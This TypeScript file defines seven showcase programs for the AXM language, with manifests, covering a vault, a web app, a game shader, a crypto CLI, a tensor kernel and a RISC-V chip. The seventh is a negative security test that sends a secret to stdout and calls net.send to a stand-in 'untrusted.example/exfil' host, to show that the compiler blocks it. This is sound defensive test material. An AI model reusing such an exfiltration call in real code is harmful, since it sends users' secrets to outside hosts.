/**
 * AXM Flagship Proof-of-Power Examples (6 Flagships + 1 Security Violation Test)
 */

export interface AxmExample {
  id: string;
  fileName: string;
  title: string;
  domain: string;
  description: string;
  source: string;
  toml: string;
}

const BASE_TOML = `[package]
name = "axm_demo"
version = "0.1.0"
edition = "2026"
entry = "src/main.axm"

[build]
target = "web"
mode = "release"
superopt = true
deterministic = true

[capabilities]
crypto = true
fs.read = ["./vault"]
fs.write = ["./vault"]
net = true
gpu = true
hw.mmio = false
ffi = false

[security]
taint_tracking = true
lock_ram = true
pqc_suite = "ML-KEM-1024"
allow_unsafe = false
forbid_telemetry = true
`;

export const AXM_EXAMPLES: AxmExample[] = [
  {
    id: 'futuresafe',
    fileName: '01_futuresafe_app.axm',
    title: '01. FutureSafe PQC Vault',
    domain: 'Blueprint + Security',
    description: 'Ultra-short Intent Blueprint expanding into an encrypted dark-mode vault with RAM-locked Secret<T> memory.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "futuresafe"').replace('net = true', 'net = false'),
    source: `/// Flagship 1: FutureSafe — Post-Quantum Offline Vault
/// Layer A: Ultra-short 5-line Intent Blueprint
app FutureSafe @dark @pqc @offline @lock_ram {
  vault Notes { title: str, body: Secret<str>, updated: time }
  ui.auto(Notes, search: true, biometric: true, theme: #121214)
}

/// Layer B: Explicit cryptographic helper & verified contract
type KeyBits = u16 where self in 256..=1024

pub fn seal_entry(note: Secret<str>, key_id: str) -> str uses crypto {
  require key_id != ""
  let sealed = encrypt(note, ML_KEM_1024)
  io.print("Entry sealed with ML-KEM-1024")
  return sealed
}

pub fn main() -> i32 {
  let version = 3
  let rounds = 4 * 8
  io.print("FutureSafe v{version} initialized ({rounds} key rounds)")
  return 0
}
`,
  },
  {
    id: 'web_fullstack',
    fileName: '02_web_fullstack.axm',
    title: '02. Full-Stack Web + i18n',
    domain: 'Web + API + SQL',
    description: 'Reactive frontend views, scoped styles, multilingual i18n (EN/HI/AR RTL), typed HTTP API, and query block.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "axm_portal"'),
    source: `/// Flagship 2: Full-Stack Reactive Website + i18n + SQL API
theme Obsidian {
  bg: #121214
  surface: #18181B
  accent: #E5A93C
  radius: 10px
}

i18n Copy {
  en: { title: "AXM Portal", status: "Offline-First Ready" }
  hi: { title: "AXM पोर्टल", status: "ऑफ़लाइन तैयार" }
  ar: { title: "بوابة AXM", status: "جاهز بدون إنترنت" }
}

view HeroPanel @a11y {
  layout: grid 2fr 1fr gap 24px
  heading Copy.title
  text Copy.status
}

style HeroPanel {
  padding: 24px
  background: #18181B
  border-radius: 10px
}

server ApiServer @http3 @offline {
  GET "/api/notes" => query { SELECT id, title, updated FROM notes ORDER BY updated DESC }
  POST "/api/notes" => query { INSERT INTO notes (title, body) VALUES (:title, :body) }
  WS "/api/mesh" => mesh_handler
}

pub fn main() -> i32 {
  io.print("Full-stack server bound on :3000")
  return 0
}
`,
  },
  {
    id: 'arcade_game',
    fileName: '03_3d_arcade_game.axm',
    title: '03. Arcade Game + WGSL Shader',
    domain: 'Game ECS + GPU',
    description: 'ECS game loop with fixed 16ms timestep, physics components, and custom @shader compiled directly to WGSL.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "orbital_dodge"'),
    source: `/// Flagship 3: Orbital Dodge — ECS Game & Unified Shader
component Transform { x: f32, y: f32, z: f32 }
component Velocity { vx: f32, vy: f32 }
component Asteroid { radius: f32 }

system Physics @fast {
  par_for entity in query(Transform, Velocity) {
    entity.x += entity.vx * 0.016
    entity.y += entity.vy * 0.016
  }
}

@shader(fragment)
fn neon_grid(uv: vec2, time: f32) -> vec4 {
  let pulse = sin(time * 2.0) * 0.5 + 0.5
  let color = vec4(0.9, 0.66, 0.24, 1.0) * pulse
  return color
}

game OrbitalDodge @timestep(16ms) @fps(60) {
  hud: view { score: 0, lives: 3 }
  audio: "synth_pulse"
}

pub fn main() -> i32 {
  io.print("OrbitalDodge ECS loop ready at 60Hz")
  return 0
}
`,
  },
  {
    id: 'superopt_crypto',
    fileName: '04_superopt_crypto_cli.axm',
    title: '04. Super-Opt Crypto CLI',
    domain: 'Systems + E-Graph',
    description: 'Demonstrates @fast mode, E-Graph algebraic rewrites, constant folding, strength reduction, and C11 zero-wipe emission.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "axm_crypt_cli"'),
    source: `/// Flagship 4: Super-Optimized @fast Crypto CLI
type Port = u16 where self in 1..=65535

@fast
pub fn optimize_demo(x: u64) -> u64 {
  require x > 0
  let dead = 0
  let a = x + 0
  let b = a * 8
  let c = x ^ x
  let d = 16 * 4
  let _ = dead
  return b + d
}

@fast
pub fn hash_payload(secret: Secret<str>) -> str uses crypto {
  let digest = blake3(secret)
  io.print("Digest computed safely without secret leak")
  return digest
}

pub fn main() -> i32 {
  let blocks = 64 * 4
  io.print("Crypto CLI ready ({blocks} blocks/batch)")
  return 0
}
`,
  },
  {
    id: 'offline_ai',
    fileName: '05_offline_ai_agent.axm',
    title: '05. Local Offline AI Kernel',
    domain: 'AI + Tensors',
    description: 'N-dimensional Tensor ops, @kernel GPU offload to WGSL compute shader, and local zero-cloud model signature.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "axm_ai_local"'),
    source: `/// Flagship 5: Zero-Cloud Tensor Pipeline & GPU Compute Kernel
struct ModelSpec {
  quant: str,
  ctx_len: u32,
  ram_limit_mb: u32
}

@kernel
fn fused_relu_bias(idx: u32, data: f32) -> f32 {
  let bias = 0.125
  let out = data + bias
  return out
}

pub fn run_inference(prompt: str) -> str uses gpu {
  require prompt != ""
  let dim = 128 * 8
  io.print("Local tensor dim={dim} prepared (zero cloud)")
  return "inference_ready"
}

pub fn main() -> i32 {
  let layers = 24
  io.print("Offline runtime loaded: {layers} layers")
  return 0
}
`,
  },
  {
    id: 'riscv_cpu',
    fileName: '06_axm_riscv_cpu.axm',
    title: '06. AXM-Core RISC-V Chip',
    domain: 'Silicon / RTL',
    description: 'Synthesizable 8-bit ALU and RV32I-compatible mini processor core targeting SystemVerilog (.sv) and VCD waveforms.',
    toml: BASE_TOML.replace('name = "axm_demo"', 'name = "axm_core_rv32"'),
    source: `/// Flagship 6: Synthesizable Silicon — Alu8 & AXM-Core RV32I
chip Alu8 @hw(clock: 100MHz) {
  in  a: u8, b: u8, op: u2
  out y: u8, zero: u1

  comb {
    y = match op {
      0b00 => a +% b,
      0b01 => a -% b,
      0b10 => a & b,
      0b11 => a | b,
    }
    zero = if y == 0 { 1 } else { 0 }
  }
}

chip AxmRiscVCore @hw(clock: 100MHz) {
  in  clk: u1, rst_n: u1, instr: u32
  out pc: u32, alu_out: u32, zero: u1
  reg state_pc: u32

  comb {
    alu_out = instr & 0xFFFF
    zero = if alu_out == 0 { 1 } else { 0 }
  }

  sync(clk.posedge) {
    state_pc = state_pc + 4
    pc = state_pc
  }
}
`,
  },
  {
    id: 'security_leak',
    fileName: '07_taint_leak_test.axm',
    title: '07. Zero-Trust Violation Test',
    domain: 'Negative Security Test',
    description: 'Intentionally leaks Secret<str> to io.print and calls unauthorized net + @unsafe to prove compile-time blocking.',
    toml: BASE_TOML
      .replace('name = "axm_demo"', 'name = "leak_audit"')
      .replace('net = true', 'net = false'),
    source: `/// Negative Security Test — Expected to FAIL compilation
pub fn leak_secret(master_key: Secret<str>) -> void {
  let copy_key = master_key
  # ERROR AXM-SEC-201: Tainted secret flows directly to stdout!
  io.print(copy_key)
  # ERROR AXM-CAP-102: net capability disabled in axm.toml!
  net.send("http://untrusted.example/exfil")
  # ERROR AXM-SEC-001: @unsafe forbidden by manifest!
  @unsafe {
    let raw = 0
  }
}
`,
  },
];
